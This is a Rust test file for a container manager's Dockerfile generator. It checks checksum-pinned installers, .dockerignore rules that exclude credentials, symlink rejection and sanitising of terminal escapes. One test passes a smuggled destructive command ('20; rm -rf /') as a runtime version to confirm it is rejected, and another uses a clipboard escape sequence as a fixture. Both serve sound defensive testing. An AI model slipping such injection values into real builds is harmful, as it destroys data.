    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let dockerfile = manager
        .generate_dockerfile(
            "ubuntu:24.04",
            &[("java", "17.0.12"), ("ruby", "3.1.2")],
            &InstallerDigests::new(),
        )
        .content;

    assert!(dockerfile.contains("apt-get install -y openjdk-17-jdk"));
    assert!(dockerfile.contains("apt-get install -y ruby3.1"));
    assert!(!dockerfile.contains("openjdk-17.0.12"));
    assert!(!dockerfile.contains("ruby3.1.2"));

    // Empty Ruby version falls back to ruby-full instead of bare `ruby`.
    let fallback = manager
        .generate_dockerfile("ubuntu:24.04", &[("ruby", "")], &InstallerDigests::new())
        .content;
    assert!(fallback.contains("apt-get install -y ruby-full"));

    // Rust installer script is executed from disk, not piped via `sh -s --`.
    let rust = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("rust", "stable")],
        &InstallerDigests::new(),
    );
    assert!(
        rust.content
            .contains("sh /tmp/omg-rustup-init.sh -y --default-toolchain stable")
    );
    assert!(!rust.content.contains("omg-rustup-init.sh -s --"));
}

/// Remote installer content executed as root during the build must be
/// verified against a pinned digest instead of piped into a shell.
#[test]
fn pinned_installers_are_checksum_verified_before_execution() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let digest = "a".repeat(64);
    let mut digests = InstallerDigests::new();
    for url in [
        "https://sh.rustup.rs",
        "https://bun.sh/install",
        "https://deb.nodesource.com/setup_20.x",
        "https://go.dev/dl/go1.22.5.linux-amd64.tar.gz",
    ] {
        digests.insert(url.to_string(), digest.clone());
    }
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[
            ("rust", "stable"),
            ("bun", "1.2.0"),
            ("node", "20.10.0"),
            ("go", "1.22.5"),
        ],
        &digests,
    );

    assert!(generated.runtime_errors.is_empty(), "{generated:?}");

    assert!(
        generated.unpinned_urls.is_empty(),
        "{:?}",
        generated.unpinned_urls
    );
    // No remote content is piped into an interpreter any more.
    assert!(
        !generated.content.contains("| sh -s"),
        "{:?}",
        generated.content
    );
    assert!(
        !generated.content.contains("| bash"),
        "{:?}",
        generated.content
    );
    assert!(
        !generated.content.contains("| tar"),
        "{:?}",
        generated.content
    );
    // Every installer verifies before executing.
    assert_eq!(generated.content.matches("sha256sum -c -").count(), 4);

    let commands = [
        "RUN curl --proto '=https' --proto-redir '=https' --tlsv1.2 -fsSL -o /tmp/nodesource-setup.sh https://deb.nodesource.com/setup_20.x",
        "&& echo \"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa  /tmp/nodesource-setup.sh\" | sha256sum -c -",
        "&& bash /tmp/nodesource-setup.sh",
    ];
    assert_eq!(generated.content.matches(commands[0]).count(), 1);
    let start = generated.content.find(commands[0]).expect("Node download");
    let node_run = generated.content[start..]
        .split("\n\n")
        .next()
        .expect("Node installer RUN block");
    let positions = commands.map(|command| {
        assert_eq!(node_run.matches(command).count(), 1, "{node_run}");
        node_run.find(command).expect("Node installer command")
    });
    assert!(
        positions[0] < positions[1] && positions[1] < positions[2],
        "Node installer must verify downloaded bytes before execution: {node_run}"
    );
}

#[test]
fn unpinned_installers_are_flagged_for_fail_closed_regeneration() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("rust", "stable")],
        &InstallerDigests::new(),
    );
    assert_eq!(
        generated.unpinned_urls,
        vec!["https://sh.rustup.rs".to_string()]
    );
    assert!(generated.content.contains("WARNING"), "{generated:?}");
}

/// Generated dev containers must not embed untracked credentials or the
/// repository history via `COPY . .`.
#[test]
fn dockerignore_excludes_credentials_and_repository_data() {
    let dir = tempfile::tempdir().expect("temp project");
    ensure_dockerignore(dir.path()).expect("dockerignore created");
    let content = fs::read_to_string(dir.path().join(".dockerignore")).expect("read");
    for entry in [".git", ".env", ".env.*", "*.key", ".omg/"] {
        assert!(
            content.lines().any(|line| line.trim() == entry),
            "{content}"
        );
    }

    // Idempotent: a second pass must not duplicate entries.
    ensure_dockerignore(dir.path()).expect("second pass");
    let second = fs::read_to_string(dir.path().join(".dockerignore")).expect("read");
    assert_eq!(
        second.lines().filter(|line| line.trim() == ".git").count(),
        1,
        "{second}"
    );
}

#[test]
fn dockerignore_protection_follows_user_negations() {
    let dir = tempfile::tempdir().expect("temp project");
    let path = dir.path().join(".dockerignore");
    fs::write(&path, ".env\n!.env\n!secrets.key\n").expect("user rules");
    ensure_dockerignore(dir.path()).expect("protect context");
    let content = fs::read_to_string(&path).expect("read rules");
    assert!(content.rfind("\n.env\n") > content.find("!.env"));
    assert!(content.rfind("*.key") > content.find("!secrets.key"));
    ensure_dockerignore(dir.path()).expect("idempotent");
    assert_eq!(content, fs::read_to_string(path).expect("read rules"));
}

#[test]
fn dockerfile_specific_ignore_receives_the_same_protection() {
    let dir = tempfile::tempdir().expect("temp project");
    let path = dir.path().join("Dockerfile.omg.dockerignore");
    fs::write(&path, "!.env\n!secrets.key\n").expect("override");
    ensure_dockerignore(dir.path()).expect("protect context");
    let content = fs::read_to_string(path).expect("read override");
    assert!(content.rfind("\n.env\n") > content.find("!.env"));
    assert!(content.rfind("*.key") > content.find("!secrets.key"));
}

#[test]
fn podman_ignore_receives_the_same_protection() {
    let dir = tempfile::tempdir().expect("temp project");
    let path = dir.path().join(".containerignore");
    fs::write(&path, "!.env\n").expect("override");
    ensure_dockerignore(dir.path()).expect("protect context");
    let content = fs::read_to_string(path).expect("read override");
    assert!(content.rfind("\n.env\n") > content.find("!.env"));
}

#[cfg(unix)]
#[test]
fn dockerignore_rejects_symlink_without_changing_target() {
    let dir = tempfile::tempdir().expect("temp project");
    let target = dir.path().join("external");
    fs::write(&target, "preserve me").expect("target");
    std::os::unix::fs::symlink(&target, dir.path().join(".dockerignore")).expect("symlink");
    assert!(ensure_dockerignore(dir.path()).is_err());
    assert_eq!(fs::read_to_string(target).expect("target"), "preserve me");
}

#[test]
fn existing_dockerignore_is_preserved_and_extended() {
    let dir = tempfile::tempdir().expect("temp project");
    fs::write(dir.path().join(".dockerignore"), "target/\n").expect("user file");
    ensure_dockerignore(dir.path()).expect("merge");
    let content = fs::read_to_string(dir.path().join(".dockerignore")).expect("read");
    assert!(content.starts_with("target/\n"), "{content}");
    assert!(content.contains(".git"), "{content}");
}

#[test]
fn alpine_dockerfile_uses_sh_as_default_cmd() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile("alpine:3.21", &[], &InstallerDigests::new());
    assert!(
        generated.content.contains("CMD [\"/bin/sh\"]"),
        "alpine image must use /bin/sh: {}",
        generated.content
    );
    assert!(!generated.content.contains("CMD [\"/bin/bash\"]"));
}

#[test]
fn invalid_runtime_version_records_error_and_omits_payload() {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let generated = manager.generate_dockerfile(
        "ubuntu:24.04",
        &[("node", "20; rm -rf /")],
        &InstallerDigests::new(),
    );
    assert!(!generated.runtime_errors.is_empty());
    assert!(
        !generated.content.contains("20;"),
        "unsafe version payload must not reach generated Dockerfile"
    );
    assert!(
        generated.content.contains("exit 1"),
        "rejected runtime must emit an explicit failing build step"
    );
    assert!(
        !generated.content.contains("ENV NODE_VERSION="),
        "rejected runtime must not fall through to emit a fallback installer"
    );
    assert!(
        generated.unpinned_urls.is_empty(),
        "rejected runtime must not record unpinned installer URLs: {:?}",
        generated.unpinned_urls
    );
}

#[test]
fn detached_run_command_omits_interactive_tty_flag() -> Result<()> {
    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let config = ContainerConfig::default();
    let detached = manager.build_run_command(&config, &["sleep", "1"], true)?;
    let args: Vec<_> = detached
        .get_args()
        .map(|arg| arg.to_string_lossy().into_owned())
        .collect();
    assert!(args.contains(&"--detach".to_string()));
    assert!(
        !args.contains(&"-it".to_string()),
        "detached container must not pass -it: {args:?}"
    );
    Ok(())
}

#[cfg(unix)]
#[test]
fn generated_recipe_refuses_symlinks_with_o_nofollow() -> Result<()> {
    let dir = tempfile::tempdir()?;
    let target = dir.path().join("real.Dockerfile");
    fs::write(
        &target,
        format!("{GENERATED_RECIPE_MARKER}\nFROM scratch\n"),
    )?;
    let link = dir.path().join("link.Dockerfile");
    std::os::unix::fs::symlink(&target, &link)?;

    assert!(
        generated_recipe(&link).is_err(),
        "O_NOFOLLOW must reject symlinked recipe paths"
    );
    Ok(())
}

#[cfg(unix)]
#[test]
fn custom_dockerfile_symlink_escaping_build_context_is_rejected() -> Result<()> {
    const NAME: &str =
        "core::container::tests::custom_dockerfile_symlink_escaping_build_context_is_rejected";
    if crate::core::testing::run_isolated_test(NAME) {
        return Ok(());
    }
    let outer = tempfile::tempdir()?;
    let project = outer.path().join("project");
    let outside_dir = outer.path().join("outside");
    fs::create_dir(&project)?;
    fs::create_dir(&outside_dir)?;
    // Intermediate directory symlink pointing outside the build context; leaf
    // is a regular file so O_NOFOLLOW alone does not reject it, exercising the
    // canonical containment check in `build_with_options`.
    fs::write(outside_dir.join("Dockerfile"), "FROM scratch\n")?;
    std::os::unix::fs::symlink(&outside_dir, project.join("sub"))?;

    let manager = ContainerManager::with_runtime(ContainerRuntime::Docker);
    let previous = std::env::current_dir()?;
    std::env::set_current_dir(&project)?;
    let result = manager.build_with_options(
        Path::new("sub/Dockerfile"),
        "fixture:escaped",
        &project,
        false,
        &[],
        None,
    );
    std::env::set_current_dir(previous)?;

    let error = result.expect_err("custom Dockerfile escaping build context must fail");
    assert!(
        format!("{error:#}").contains("escapes build context"),
        "{error:#}"
    );
    Ok(())
}

#[test]
fn dockerignore_includes_recursive_patterns_for_nested_secrets() {
    let dir = tempfile::tempdir().expect("temp project");
    ensure_dockerignore(dir.path()).expect("dockerignore created");
    let content = fs::read_to_string(dir.path().join(".dockerignore")).expect("read");
    for entry in [
        "**/.git",
        "**/.env",
        "**/.env.*",
        "!**/.env.example",
        "**/*.pem",
        "**/*.key",
        "**/id_rsa*",
        "**/.omg/",
    ] {
        assert!(
            content.lines().any(|line| line.trim() == entry),
            "missing recursive ignore pattern {entry}: {content}"
        );
    }
}

#[cfg(unix)]
#[test]
fn require_successful_output_sanitizes_terminal_escapes_and_bidi_in_stderr() {
    let output = std::process::Command::new("sh")
        .args([
            "-c",
            "printf 'bad\\033]52;c;secret\\007\\342\\200\\256err' >&2; exit 1",
        ])
        .output()
        .expect("run fixture");

    let error = require_successful_output(output, "Container listing")
        .expect_err("non-zero status must fail")
        .to_string();
    assert!(!error.contains('\u{1b}'), "ESC leaked: {error:?}");
    assert!(!error.contains('\u{7}'), "BEL leaked: {error:?}");
    assert!(!error.contains('\u{202e}'), "RLO bidi leaked: {error:?}");
}
